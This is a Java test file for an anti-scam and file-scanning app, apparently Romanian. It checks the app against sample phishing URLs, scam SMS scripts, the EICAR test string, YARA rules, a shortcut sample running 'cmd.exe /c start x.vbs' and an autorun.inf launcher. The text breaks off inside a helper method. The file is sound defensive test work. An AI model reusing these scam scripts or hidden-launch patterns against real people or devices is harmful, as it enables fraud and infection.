package com.kira.mobile;

import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.io.ByteArrayInputStream;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Set;

/**
 * Offline tests for the link, message, score and file-reading engines (no Android, no internet, no libraries).
 * Run: bash tools/tests/run-tests.sh
 * Each test is either a known attack that must be caught, or a legitimate case that must NOT be flagged
 * (false positives matter as much as missed attacks).
 */
public final class KiraTests {
    private static int passed, failed;
    private static final List<String> failures = new ArrayList<String>();
    private static LinkAnalyzer la;

    public static void main(String[] args) throws Exception {
        File assets = new File(args.length > 0 ? args[0] : "app/src/main/assets");
        la = new LinkAnalyzer(assets);

        version302();
        urlRegressions();
        urlRedirects();
        shortLinks();
        messages();
        reportCases();
        messageRulesFile(assets);
        scoring();
        fileReading(assets);
        yaraLite(assets);
        archives(assets, new File(args.length > 1 ? args[1] : "."));
        knowledgePacks(assets);
        usbGuard();
        ownCode(assets, new File(args[1]));
        textModel(assets, new File(args[1]));
        cases250();
        cases260(assets, new File(args[1]));
        cases261(assets);
        cases262(assets);
        bigFiles(assets);
        cases270(assets);
        auditFixes(new File(args[1]));
        archives280(assets, new File(args[1]));
        cases280(assets);
        links290();
        messages290();
        apps290(assets);
        files290(assets);
        rules300(assets);
        permissions300(assets);
        safety300(assets);
        pdf300(assets);
        messages300();
        qr300();

        System.out.println();
        System.out.println(passed + " teste trecute, " + failed + " picate.");
        for (String f : failures) System.out.println("  PICAT: " + f);
        System.exit(failed == 0 ? 0 : 1);
    }

    // ------------------------------------------------------------------ URL: what already worked must keep working

    static void urlRegressions() {
        threat("https://paypal-secure-login.com/verify", "domeniu fals cu numele PayPal");
        threat("https://paypal.com.account-verify.xyz/login", "subdomeniu înșelător");
        threat("https://p\u0430ypal.com/", "litere chirilice (homograf)");
        threat("https://www.paypal.com@evil.example/", "truc cu @");
        notThreat("https://www.paypal.com/signin", "PayPal oficial");
        notThreat("https://www.bancatransilvania.ro/", "BT oficial");
        notThreat("https://github.com/BIV9925/Kira", "GitHub");
        notThreat("https://www.emag.ro/telefoane/c", "eMAG oficial");
        Verdict doc = la.analyze("http://192.0.2.10/login", false);
        check(doc.level != Verdict.Level.CLEAN, "IP de documentație semnalat");
        Verdict http = la.analyze("http://example.org/", false);
        check(!http.isThreat() && "http".equals(http.tier), "http simplu: doar avertisment, nu pericol");
    }

    // ------------------------------------------------------------------ URL: redirects, encodings, fragments, nesting

    static void urlRedirects() {
        Verdict g = la.analyze("https://www.google.com/url?q=https://paypal-verify-account.xyz/login", false);
        check(g.isThreat(), "redirect prin google.com/url către phishing");
        check(g.redirectTo != null && g.redirectTo.contains("paypal-verify-account.xyz"), "destinația finală afișată (google)");
        check(hasReason(g, "destinația finală: paypal-verify-account.xyz"), "domeniu inițial vs final (google)");

        Verdict dbl = la.analyze("https://example.com/r?u=https%253A%252F%252Fpaypal-login.top%252Fverify", false);
        check(dbl.isThreat(), "parametru codat de două ori către phishing");

        Verdict triple = la.analyze("https://example.com/r?u=https%25253A%25252F%25252Fpaypal-login.top%25252Fverify", false);
        check(triple.isThreat(), "parametru codat de trei ori către phishing");

        Verdict frag = la.analyze("https://example.com/#https://paypal-secure.xyz/login", false);
        check(frag.isThreat(), "destinație ascunsă după #");
        check(hasReason(frag, "după „#”"), "explică trucul cu #");

        Verdict frag2 = la.analyze("https://app.example.net/#/login?redirect=https%3A%2F%2Frevolut-verify.top%2Fsignin", false);
        check(frag2.isThreat(), "redirect în parametru după #/login?redirect=");

        Verdict b64 = la.analyze("https://track.example.com/c?url=aHR0cHM6Ly9wYXlwYWwtbG9naW4udG9wL3ZlcmlmeQ==", false);
        check(b64.isThreat(), "destinație codată base64");
        check(hasReason(b64, "base64"), "explică base64");

        Verdict nested = la.analyze("https://a.example.com/?u=https://b.example.org/?next=https://paypal-login.top/verify", false);
        check(nested.isThreat(), "destinații imbricate (link în link în link)");
        check(nested.redirectTo != null && nested.redirectTo.contains("paypal-login.top"), "destinația cea mai adâncă este cea afișată");

        Verdict path = la.analyze("https://out.example.com/go/https://paypal-login.top/verify", false);
        check(path.isThreat(), "destinație lipită în cale");

        Verdict open = la.analyze("https://www.google.com/url?q=https://some-unknown-blog.example/", false);
        check(open.level == Verdict.Level.INFO && open.riskScore >= 20 && open.riskScore < 40, "site oficial folosit ca trambulină: atenție, nu suspect");

        Verdict official = la.analyze("https://accounts.google.com/signin?continue=https://mail.google.com/mail/", false);
        check(!official.isThreat() && official.riskScore < 20, "redirect oficial către site oficial: fără alarmă");

        Verdict plainFrag = la.analyze("https://ro.wikipedia.org/wiki/Romania#Istorie", false);
        check(!plainFrag.isThreat() && plainFrag.riskScore < 20, "fragment normal (#Istorie) nu este semnalat");
    }

    // ------------------------------------------------------------------ "Află destinația"

    static void shortLinks() {
        Verdict s = la.analyze("https://bit.ly/3abcXYZ", false);
        check(s.shortened && !s.isThreat(), "link scurtat recunoscut, fără verdict de pericol");

        LinkAnalyzer.Resolution none = new LinkAnalyzer.Resolution();
        none.hops.add("https://bit.ly/3abcXYZ");
        none.finalUrl = "https://bit.ly/3abcXYZ";
        none.problem = "Serviciul bit.ly nu a dat nicio destinație (răspuns HTTP 404).";
        Verdict n = la.analyzeResolution("https://bit.ly/3abcXYZ", none, false);
        check(hasReason(n, "nu a dat nicio destinație") && hasReason(n, "necunoscută"), "fără destinație: spune clar, nu repetă analiza");
        check(!n.shortened, "fără buton „Află destinația” repetat");

        LinkAnalyzer.Resolution chain = new LinkAnalyzer.Resolution();
        chain.hops.add("https://bit.ly/3abc");
        chain.hops.add("https://tinyurl.com/xyz");
        chain.hops.add("https://paypal-login.top/verify");
        chain.finalUrl = "https://paypal-login.top/verify";
        Verdict c = la.analyzeResolution("https://bit.ly/3abc", chain, false);
        check(c.isThreat(), "lanț scurtat către phishing: pericol");
        check(hasReason(c, "bit.ly  →  tinyurl.com  →  paypal-login.top"), "afișează lanțul complet");
        check(hasReason(c, "Domeniul inițial: bit.ly") && hasReason(c, "domeniul final: paypal-login.top"), "domeniu inițial și final");

        LinkAnalyzer.Resolution ok = new LinkAnalyzer.Resolution();
        ok.hops.add("https://bit.ly/gh");
        ok.hops.add("https://github.com/BIV9925/Kira");
        ok.finalUrl = "https://github.com/BIV9925/Kira";
        check(!la.analyzeResolution("https://bit.ly/gh", ok, false).isThreat(), "lanț scurtat către site legitim: fără alarmă");

        check("https://example.com/x".equals(LinkAnalyzer.findHtmlRedirect("<html><meta http-equiv=\"refresh\" content=\"0;URL=https://example.com/x\"></html>")), "HTML: meta refresh");
        check("https://example.com/y".equals(LinkAnalyzer.findHtmlRedirect("<script>window.location.replace(\"https://example.com/y\")</script>")), "HTML: location.replace");
        check("https://example.com/z?a=1&b=2".equals(LinkAnalyzer.findHtmlRedirect("<meta content='0; url=https://example.com/z?a=1&amp;b=2' http-equiv='refresh'>")), "HTML: meta refresh inversat + &amp;");
        check(LinkAnalyzer.findHtmlRedirect("<html><body>Hello</body></html>") == null, "HTML fără redirect");
    }

    // ------------------------------------------------------------------ messages

    static void messages() {
        // legitimate messages that used to look like scams
        notScam("Codul tău de autentificare BT Pay este 482913. Nu divulga nimănui acest cod. Banca nu îți va cere niciodată codul.", 0, "SMS real cu cod OTP + avertisment");
        notScam("ING: Codul de confirmare pentru plata de 120,50 RON la EMAG este 739102. Nu comunicați acest cod nimănui.", 0, "SMS real ING 3D Secure");
        notScam("Tranzacție card ****1234: 150 RON la Kaufland. Dacă nu recunoști tranzacția, sună la numărul de pe spatele cardului.", 0, "notificare tranzacție card");
        notScam("Livrarea comenzii tale eMAG este programată mâine între 10 și 14. Curierul te va suna înainte.", 0, "notificare livrare legitimă");
        notScam("Revolut: Nu vă vom cere niciodată codul PIN, parola sau codurile din SMS. Nu le comunicați nimănui, nici angajaților noștri.", 0, "avertisment de securitate al băncii");
        notScam("Codul tău WhatsApp: 123-456. Nu trimite acest cod nimănui.", 0, "SMS real WhatsApp cu cod");
        notScam("Telegram code: 54821. Do not give this code to anyone, even if they say they are from Telegram!", 0, "SMS real Telegram (engleză)");
        notScam("BCR: Cardul tău a fost blocat temporar după 3 introduceri greșite ale PIN-ului. Îl poți debloca din aplicația George.", 0, "card blocat după PIN greșit: cel mult atenție", true);
        notScam("Urgent: ședința de mâine se mută la ora 10, te rog anunță și echipa.", 0, "mesaj urgent, dar normal");
        Verdict legit = la.analyzeMessage("Codul tău de autentificare BT Pay este 482913. Nu divulga nimănui acest cod.", 0);
        check(legit != null && legit.level == Verdict.Level.CLEAN && hasReason(legit, "avertisment corect"), "explică de ce SMS-ul real e în regulă");

        // scams
        scam("Salut! Ți-am trimis din greșeală un cod de 6 cifre prin SMS, poți să mi-l trimiți te rog? E urgent", 0, 70, "furt cont WhatsApp: cod „din greșeală”");
        scam("Bună, te rog votează-mă la concurs! Îți vine un cod pe SMS, trimite-mi-l și gata", 0, 70, "furt cont prin „vot”");
        scam("Hey, mi-a venit codul de verificare WhatsApp pe numărul tău, mi-l poți da?", 0, 70, "cod WhatsApp cerut");
        scam("Ca să primești coletul, formează **21*0722111222# și apasă apel.", 0, 70, "redirecționare apeluri **21*");
        scam("Nu spune nimănui, dar trimite-mi codul primit acum pe SMS.", 0, 70, "negație folosită ca acoperire");
        scam("FAN Courier: coletul dvs. este reținut. Achitați taxa de 2,99 lei aici: https://fan-colet.top/plata", 1, 40, "colet reținut + taxă + link");
        scam("Contul dvs. ING a fost suspendat. Confirmați datele aici urgent: https://ing-verificare.xyz", 1, 40, "cont suspendat + confirmare date + link");
        scam("Mama, am număr nou, telefonul mi s-a stricat. Am nevoie urgent de bani, îți explic mai târziu.", 0, 40, "rudă cu număr nou cere bani");
        scam("Am nevoie de codul de 6 cifre care ți-a venit acum, e pentru contul meu de WhatsApp.", 0, 70, "cere codul de 6 cifre");
        scam("Pentru a evita blocarea contului, răspundeți cu codul primit prin SMS în 10 minute.", 0, 60, "răspunde cu codul");
        scam("Introduceți datele cardului și codul CVV pentru a primi rambursarea.", 0, 60, "cere date de card și CVV");
        scam("Felicitări, ați câștigat un iPhone! Plătiți doar taxa de livrare de 9 lei: https://premiu-iphone.top", 1, 40, "premiu fals + taxă + link");
    }

    // ------------------------------------------------------------------ the 17 cases of the December 2026 test report (+ the negation examples)

    static void reportCases() {
        // frauds the report found missed or under-scored
        scam("Bună ziua, sunt de la departamentul de securitate ING. Am detectat o tentativă de fraudă pe contul dumneavoastră. "
            + "Pentru a vă proteja economiile trebuie să transferați imediat toți banii într-un cont de siguranță pe care vi-l comunicăm noi. "
            + "Nu închideți telefonul și nu vorbiți cu nimeni de la sucursală.", 0, 80, "raport 1: ING „cont de siguranță” (era 0/100)");
        scam("Felicitări! Fondurile dumneavoastră crypto pierdute (2,4 BTC) au fost recuperate de echipa noastră. Pentru a le debloca și a le retrage "
            + "în portofel trebuie să achitați o taxă de procesare de 350 USDT. După plată, suma va fi transferată în 24 de ore.", 0, 70,
            "raport 2: crypto recovery cu taxă în avans (nu era analizat)");
        scam("Bună ziua! Ați fost selectat pentru postul de operator date, lucru de acasă, 300 lei/zi, fără experiență. Pentru înscriere "
            + "trebuie să plătiți o taxă de înregistrare de 150 lei pentru contract și training. Locurile sunt limitate, confirmați azi.", 0, 60,
            "raport 3: recrutare falsă cu taxă (era 0/100)");
        scam("Ajută-l pe micuțul Andrei să facă operația în străinătate! Orice donație contează. Trimite-ne o poză cu cardul, față-verso, "
            + "ca să putem procesa donația mai repede.", 0, 75, "raport 4: donație falsă cu fotografie de card (era 0/100)");
        scam("ALERTĂ Android Security: Telefonul dumneavoastră este infectat cu 3 viruși! Datele bancare sunt în pericol. "
            + "Instalați imediat aplicația de curățare de pe linkul de mai jos pentru a elimina amenințările.", 0, 60,
            "raport 5: fals Android Security (nu era analizat)");
        scam("Microsoft Support: am detectat activitate suspectă pe calculatorul dumneavoastră. Pentru remediere, instalați AnyDesk "
            + "și comunicați-ne codul de 9 cifre afișat, ca tehnicianul nostru să se conecteze.", 0, 85, "raport 6: fals Microsoft/AnyDesk (era 70)");
        scam("Apple Support: ID-ul dumneavoastră Apple a fost blocat din motive de securitate. Sunați imediat la +40 31 630 1234 pentru a-l debloca, "
            + "altfel datele din iCloud vor fi șterse.", 0, 60, "raport 7: fals Apple Support (era 30)");
        scam("Alertă de securitate: cineva a încercat să se conecteze la contul tău din Rusia. Dacă nu ai fost tu, confirmă identitatea în 2 ore, "
            + "altfel contul va fi șters definitiv.", 0, 50, "raport 8: falsă alertă de securitate (era 41)");
        scam("Hey, mi-a venit codul de verificare WhatsApp pe numărul tău din greșeală, mi-l poți trimite te rog?", 0, 80, "raport 9: WhatsApp furt OTP (era 80, bun)");
        scam("Pentru rambursarea sumei de 249 lei introduceți numărul cardului, data expirării și codul CVV aici: https://refund-ro.top/r", 1, 75,
            "raport 10: rambursare falsă cu CVV (era 75, bun)");
        scam("DHL: Coletul dumneavoastră nu a putut fi livrat din cauza adresei incomplete. Confirmați adresa și plătiți 1,99 EUR pentru relivrare: "
            + "https://dhl-redelivery.top/ro", 1, 60, "raport 11: DHL fals (era 38)");
        scam("Bună! Am cumpărat produsul tău de pe OLX și am plătit deja prin Livrare OLX. Ca să primești banii, accesează linkul și introdu "
            + "datele cardului pentru confirmarea plății: https://olx-livrare.shop/pay/839", 1, 75, "raport 17: Marketplace fals (era 45)");

        // legitimate messages that must stay calm
        notScam("DHL Express: Expedierea 1234567890 de la Zalando va fi livrată mâine între 09:00 și 13:00. Urmăriți sau modificați livrarea pe dhl.com. "
            + "Nu este necesară nicio plată.", 1, "raport 12: DHL legitim (era 38, fals pozitiv)");
        notScam("Factura ta Orange pentru luna noiembrie, în valoare de 54,20 lei, este disponibilă în contul Orange. Scadența este 20.12. "
            + "Pentru a evita întreruperea serviciilor, te rugăm să achiți la timp din aplicație. Nu plăti niciodată prin linkuri primite pe SMS. "
            + "Orange nu îți va cere niciodată prin SMS datele cardului sau parola. Nu răspunde la acest mesaj.", 0, "raport 13: factură legitimă cu negații (era 70, fals pozitiv)");
        notScam("ING: Ai primit 500,00 RON de la ION POPESCU în contul RO49INGB0000999900001234. Sold disponibil: 2.340,15 RON.", 0, "raport 14: ING legitim");
        notScam("ING: Codul tău de autorizare pentru plata de 89,99 RON la ZALANDO este 551203. Nu comunica acest cod nimănui, nici angajaților ING.", 0, "raport 14: OTP legitim");
        notScam("Salut! Ajung pe la 7 diseară, iau eu pâine. Ne vedem la cină.", 0, "raport 15: mesaj personal obișnuit");
        notScam("Netflix: Abonamentul tău a fost reînnoit. Am încasat 13,99 EUR de pe cardul care se termină în 4821. Îl poți gestiona din aplicație.", 0,
            "raport 16: notificare legitimă de abonament");

        // the negation examples from the request
        Verdict send = la.analyzeMessage("Te rog, trimite codul primit acum pe SMS.", 0);
        check(send.level != Verdict.Level.CLEAN && send.riskScore >= 40, "„Trimite codul” = risc (primit " + send.levelText() + " " + send.riskScore + ")");
        notScam("Nu comunica nimănui codul primit prin SMS.", 0, "„Nu comunica nimănui codul” = avertisment legitim");
        Verdict transfer = la.analyzeMessage("Transferă banii în contul pe care ți l-am dat, te rog.", 0);
        check(transfer.level != Verdict.Level.CLEAN && transfer.riskScore >= 40, "„Transferă banii” = risc (primit " + transfer.levelText() + " " + transfer.riskScore + ")");
        notScam("Nu transfera bani nimănui care te sună în numele băncii.", 0, "„Nu transfera bani” = avertisment legitim");
        scam("Nu ezita să ne trimiți codul primit prin SMS ca să finalizăm verificarea.", 0, 60, "„nu ezita să trimiți codul” nu e un avertisment");

        // other categories required by the update
        scam("Echipa WhatsApp: contul tău va fi dezactivat în 24 de ore. Pentru a-l păstra, trimite-ne codul de 6 cifre primit prin SMS.", 0, 80, "fals suport WhatsApp + OTP");
        scam("Poliția Română: aveți o amendă neplătită de 850 lei și un dosar penal deschis. Plătiți imediat pentru a evita arestarea.", 0, 50, "amenințare poliție + plată");
        scam("Mamă, am avut un accident și sunt la spital, telefonul mi s-a stricat. Am nevoie urgent de bani, trimite-mi 2000 lei pe Revolut.", 0, 60, "urgență emoțională + bani");
        scam("Pentru a primi premiul de 5000 lei trebuie să achitați mai întâi o taxă de procesare de 49 lei.", 0, 55, "taxă în avans pentru premiu");
        scam("Cumpără 3 carduri Google Play de câte 100 euro și trimite-mi codurile, e pentru șeful nostru.", 0, 60, "plată cu carduri cadou");
        scam("BCR: Contul dvs. a fost restricționat. Descărcați aplicația de securitate BCR Protect de aici: https://bcr-protect.top/app.apk", 1, 60, "aplicație bancară falsă (APK)");
        scam("Security alert: your account has been suspended. Verify your account details within 24 hours or it will be deleted: https://secure-login.xyz", 1, 50, "phishing în engleză");
        scam("Bel ons direct, uw rekening is geblokkeerd. Zet uw geld op een veilige rekening die wij voor u openen.", 0, 70, "„veilige rekening” (olandeză)");
        notScam("Rambursarea de 49,99 lei pentru comanda 123 a fost procesată și va apărea în cont în 3-5 zile lucrătoare.", 0, "rambursare legitimă");
        notScam("Descarcă aplicația George din Google Play pentru a vedea extrasul. BCR nu îți cere niciodată datele cardului prin SMS.", 0, "invitație legitimă la aplicația oficială");
        notScam("Comanda ta eMAG a fost predată curierului. Plata se face ramburs la livrare: 120 lei.", 0, "plată ramburs legitimă");
        notScam("Am folosit AnyDesk la serviciu ieri, merge bine pe Linux.", 0, "simplă mențiune AnyDesk", true);
        notScam("Avem nevoie de voluntari pentru strângerea de fonduri de sâmbătă la școală. Cine poate ajuta?", 0, "donații fără cerere de date");

        // every message gets a visible text result, also without links and without findings
        Verdict plain = la.analyzeMessage("Salut, ce faci? Ne vedem mâine la cafea?", 0);
        check(plain != null && plain.level == Verdict.Level.CLEAN && !plain.reasons.isEmpty(), "mesaj fără link și fără semne: rezultat afișat (nu „Niciun link găsit”)");
        Verdict tiny = la.analyzeMessage("ok", 0);
        check(tiny != null && tiny.status == Verdict.Status.UNSCANNABLE && !"Curat".equals(tiny.levelText()), "text prea scurt: „Imposibil de analizat”, nu „Curat”");
    }

    static void messageRulesFile(File assets) throws Exception {
        MessageEngine e;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/message_rules.txt"))) { e = new MessageEngine(in); }
        check(e.errors.isEmpty(), "fișierul de reguli pentru mesaje se încarcă fără erori " + e.errors);
        check(e.size() >= 40, "cel puțin 40 de reguli de mesaje (" + e.size() + ")");
        // a Knowledge Pack can switch a rule off and add a new one, without touching the app
        String pack = "version = test\n@TEST_WORD = \\bzorblax\\b\nTEST_RULE | banca | 70 | strong | all=@TEST_WORD | test\nPRIZE | off\n";
        MessageEngine e2;
        try (InputStream a = new java.io.FileInputStream(new File(assets, "rules/message_rules.txt"));
             InputStream b = new ByteArrayInputStream(pack.getBytes(StandardCharsets.UTF_8))) { e2 = new MessageEngine(a, b); }
        check(e2.analyze("Mesaj de test cu zorblax inclus aici.", 0).level == Verdict.Level.SUSPICIOUS, "pachet: regulă nouă adăugată fără reinstalare");
        check(e2.size() == e.size(), "pachet: o regulă adăugată + una dezactivată");
        MessageEngine bad = new MessageEngine(new ByteArrayInputStream("@X = (unclosed\nR | banca | 50 | - | all=@X | t\n".getBytes(StandardCharsets.UTF_8)));
        check(!bad.errors.isEmpty() && bad.size() == 0, "regulă cu tipar greșit: raportată și dezactivată, nu aplicată greșit");
    }

    // ------------------------------------------------------------------ score

    static void scoring() {
        Verdict v = new Verdict();
        v.combinedScore = true;
        v.add(Verdict.Level.INFO, 25, "a"); v.add(Verdict.Level.INFO, 15, "b"); v.add(Verdict.Level.INFO, 10, "c");
        check(v.riskScore < 50, "semnele slabe nu se adună până la „suspect” (" + v.riskScore + ")");
        Verdict w = new Verdict();
        w.combinedScore = true;
        w.add(Verdict.Level.SUSPICIOUS, 70, "a"); w.add(Verdict.Level.SUSPICIOUS, 60, "b");
        check(w.riskScore >= 85 && w.riskScore < 100, "două semne puternice: risc ridicat, dar nu 100 fără confirmare (" + w.riskScore + ")");
        Verdict old = new Verdict();
        old.add(Verdict.Level.INFO, 40, "a"); old.add(Verdict.Level.INFO, 30, "b");
        check(old.riskScore == 70, "aplicațiile și fișierele păstrează scorul vechi");
        check("risc scăzut".equals(Verdict.band(10)) && "atenție".equals(Verdict.band(25)) && "suspect".equals(Verdict.band(55))
            && "risc ridicat".equals(Verdict.band(75)) && "periculos".equals(Verdict.band(95)), "treptele 0-19/20-39/40-69/70-89/90-100");
        Verdict one = la.analyze("https://cheap-site.shop/", false);
        check(!one.isThreat(), "doar extensie ieftină (.shop): nu e verdict negativ");
        check(la.analyze("https://example.com/", false).reasons.get(0).contains("nu garantează"), "„nu am găsit semne” nu înseamnă „sigur”");
    }

    // ------------------------------------------------------------------ files: EICAR read through a provider that fails at the end

    static final String EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    static void fileReading(File assets) throws Exception {
        check(EICAR.length() == 68, "șirul EICAR are 68 de caractere");
        ContentRules rules;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }

        // 1) the whole file arrives, then the provider throws on the last read and on close (what the phone showed)
        TolerantInputStream t = new TolerantInputStream(new FailingStream(EICAR.getBytes(StandardCharsets.ISO_8859_1), true, true));
        ContentRules.Matcher m = rules.newMatcher();
        StreamFeeder.feed(m, t, 8L * 1024 * 1024);
        t.close();
        check(t.count() == 68, "toate cele 68 de octeți au fost păstrate");
        check(t.error() != null, "eroarea furnizorului e reținută (pentru mesaj)");
        check(hasRule(m, "EICAR_TEST"), "EICAR detectat deși furnizorul aruncă IOException la final");

        // 2) nothing arrives: the error must still be thrown so the scanner can try the second way to open the file
        boolean thrown = false;
        try { new TolerantInputStream(new FailingStream(new byte[0], true, false)).read(new byte[10], 0, 10); }
        catch (IOException e) { thrown = true; }
        check(thrown, "fără date: eroarea ajunge la scanner (încearcă altă metodă)");

        // 3) normal file
        TolerantInputStream ok = new TolerantInputStream(new ByteArrayInputStream((EICAR + "\r\n").getBytes(StandardCharsets.ISO_8859_1)));
        ContentRules.Matcher m2 = rules.newMatcher();
        StreamFeeder.feed(m2, ok, 8L * 1024 * 1024);
        check(ok.error() == null && hasRule(m2, "EICAR_TEST"), "EICAR detectat în fișier normal (cu rând nou la final)");

        check(TolerantInputStream.describe(new IOException("Remote error: Transport endpoint\nis not connected")).equals("IOException: Remote error: Transport endpoint is not connected"),
            "mesajul de eroare e scurt și pe un rând");
    }

    // ------------------------------------------------------------------ YARA-lite

    static List<String> yaraHits(YaraLite y, byte[] data) {
        YaraLite.Scanner sc = y.newScanner();
        // fed in small pieces: a string split across two reads must still be found
        for (int i = 0; i < data.length; i += 7) sc.feed(java.util.Arrays.copyOfRange(data, i, Math.min(data.length, i + 7)), Math.min(7, data.length - i));
        byte[] head = java.util.Arrays.copyOf(data, Math.min(256, data.length));
        List<String> out = new ArrayList<String>();
        for (YaraLite.Rule r : sc.matches(data.length, head, head.length)) out.add(r.name);
        return out;
    }

    static void yaraLite(File assets) throws Exception {
        YaraLite base;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/yara/kira_base.yar"))) { base = new YaraLite(in); }
        check(base.errors.isEmpty() && base.size() >= 6, "regulile YARA de bază se încarcă (" + base.size() + ") " + base.errors);

        YaraLite y = new YaraLite("rule T1 { strings: $a = \"Hello\" nocase $b = { 4D 5A } condition: $a and $b at 0 }\n"
            + "rule T2 { meta: severity = \"info\" strings: $w = \"evil\" wide condition: #w >= 2 }\n"
            + "rule T3 { strings: $s1 = \"one\" $s2 = \"two\" $s3 = \"three\" condition: 2 of ($s*) and filesize < 1KB }\n"
            + "rule T4 { condition: uint16(0) == 0x5A4D and not uint32be(0) == 0x7F454C46 }");
        check(y.errors.isEmpty() && y.size() == 4, "YARA-lite: nocase, hex, at, wide, #count, N of ($s*), filesize, uint " + y.errors);
        byte[] pe = ("MZ.... HELLO world").getBytes(StandardCharsets.ISO_8859_1);
        List<String> h = yaraHits(y, pe);
        check(h.contains("T1") && h.contains("T4"), "YARA-lite: „$b at 0” și nocase găsite " + h);
        check(!yaraHits(y, ("xxMZ hello").getBytes(StandardCharsets.ISO_8859_1)).contains("T1"), "YARA-lite: „at 0” nu se potrivește în altă poziție");
        byte[] wide = "e\0v\0i\0l\0 e\0v\0i\0l\0".getBytes(StandardCharsets.ISO_8859_1);
        check(yaraHits(y, wide).contains("T2"), "YARA-lite: șir „wide” (UTF-16) numărat de 2 ori");
        check(yaraHits(y, "one two".getBytes(StandardCharsets.ISO_8859_1)).contains("T3")
            && !yaraHits(y, "one only".getBytes(StandardCharsets.ISO_8859_1)).contains("T3"), "YARA-lite: „2 of ($s*)”");

        // unsupported features are refused with an explanation, never matched approximately
        check(!YaraLite.validate("rule R { strings: $a = /ab+c/ condition: $a }").isEmpty(), "YARA-lite refuză expresii regulate");
        check(!YaraLite.validate("rule R { strings: $a = { 4D ?? 90 } condition: $a }").isEmpty(), "YARA-lite refuză hex cu ??");
        check(!YaraLite.validate("import \"pe\"\nrule R { condition: pe.number_of_sections > 2 }").isEmpty(), "YARA-lite refuză modulele (pe)");
        check(!YaraLite.validate("rule R { strings: $a = \"x\" fullword condition: $a }").isEmpty(), "YARA-lite refuză „fullword”");
        YaraLite mixed = new YaraLite("rule Good { strings: $a = \"ok\" condition: $a }\nrule Bad { strings: $a = /x/ condition: $a }");
        check(mixed.size() == 1 && mixed.errors.size() == 1, "o regulă greșită nu le strică pe celelalte");

        // the bundled rules on realistic samples
        byte[] lnk = new byte[400];
        lnk[0] = 0x4C;
        byte[] cmd = "C:\\Windows\\System32\\cmd.exe /c start x.vbs".getBytes(StandardCharsets.UTF_16LE);
        System.arraycopy(cmd, 0, lnk, 100, cmd.length);
        check(yaraHits(base, lnk).contains("Kira_LNK_Hidden_Command"), "scurtătură .lnk care rulează cmd ascuns (șir UTF-16)");
        byte[] okLnk = new byte[400]; okLnk[0] = 0x4C;
        byte[] doc = "C:\\Users\\Ana\\Documents\\Raport.docx".getBytes(StandardCharsets.UTF_16LE);
        System.arraycopy(doc, 0, okLnk, 100, doc.length);
        check(!yaraHits(base, okLnk).contains("Kira_LNK_Hidden_Command"), "scurtătură normală către un document: nesemnalată");
        check(yaraHits(base, "[AutoRun]\r\nopen=setup.exe\r\nicon=a.ico\r\n".getBytes(StandardCharsets.ISO_8859_1)).contains("Kira_Autorun_Inf_Launch"), "autorun.inf cu open=");
        check(!yaraHits(base, "[autorun]\r\nlabel=STICK\r\nicon=a.ico\r\n".getBytes(StandardCharsets.ISO_8859_1)).contains("Kira_Autorun_Inf_Launch"), "autorun.inf doar cu iconiță: nesemnalat");
    }

    // ------------------------------------------------------------------ files in context: source archives, XMRig, EICAR, corrupt/partial

    static ContentAnalyzer analyzer(File assets) throws Exception {
        ContentRules rules;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }
        YaraLite yara;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/yara/kira_base.yar"))) { yara = new YaraLite(in); }
        final File tmp = new File(System.getProperty("java.io.tmpdir"), "kira-test-" + System.nanoTime());
        return new ContentAnalyzer(rules, yara, new ContentAnalyzer.Hooks() {
            public String knownHash(String sha) { return sha.equals(EICAR_SHA) ? "EICAR-Test-File" : null; }
            public String hashSource(String sha) { return "eicar.org"; }
            public boolean allowedHash(String sha) { return false; }
            public Verdict scanApk(File apk, String name) { return null; }
            public File tempDir() { return tmp; }
            public boolean cancelled() { return false; }
            public Verdict link(String url) { return la.analyze(url, false); }
        });
    }

    static final String EICAR_SHA = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f";

    /** Scans one in-memory file the way FileScanner does (rules + YARA + archive walk). */
    static Verdict scanBytes(ContentAnalyzer a, File assets, String name, byte[] data) throws Exception {
        ContentRules rules;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/kira_rules.txt"))) { rules = new ContentRules(in); }
        YaraLite yara;
        try (InputStream in = new java.io.FileInputStream(new File(assets, "rules/yara/kira_base.yar"))) { yara = new YaraLite(in); }
        Verdict v = new Verdict(); v.target = name;
        ContentRules.Matcher m = rules.newMatcher(); YaraLite.Scanner ys = yara.newScanner();
        m.feed(data, data.length); ys.feed(data, data.length);
        byte[] head = java.util.Arrays.copyOf(data, Math.min(ContentAnalyzer.HEAD, data.length));
        if (Hashing.sha256(data).equals(EICAR_SHA)) { v.add(Verdict.Level.MALWARE, 100, "EICAR (hash)"); v.confirmed = true; }
        a.applyMatches(m.matches(), ys.matches(data.length, head, head.length), ContentAnalyzer.kind(name, head, head.length), null, head, head.length, data.length, v);
        boolean zip = data.length > 4 && data[0] == 'P' && data[1] == 'K';
        if (zip) a.scanZip(new ByteArrayInputStream(data), name, data.length, 0, v, new ContentAnalyzer.ZipState(), name.endsWith(".docx"));
        String open = ContentAnalyzer.openableArchive(head, head.length);
        if (open != null) {
            File f = File.createTempFile("kira-arhiva", ".bin");
            java.nio.file.Files.write(f.toPath(), data);
            a.scanArchive(f, open, name, v, new ContentAnalyzer.ZipState());
            f.delete();
        }
        if (FileClues.wants(name, head, head.length)) a.applyClues(name, data, data.length, null, v);
        String fmt = ContentAnalyzer.unsupportedArchive(head, head.length);
        if (fmt != null) v.incomplete(Verdict.Status.PARTIAL, "arhivă " + fmt);
        return v;
    }

    static byte[] zip(Object... nameAndData) throws Exception {
        java.io.ByteArrayOutputStream b = new java.io.ByteArrayOutputStream();
        try (java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(b)) {
            for (int i = 0; i < nameAndData.length; i += 2) {
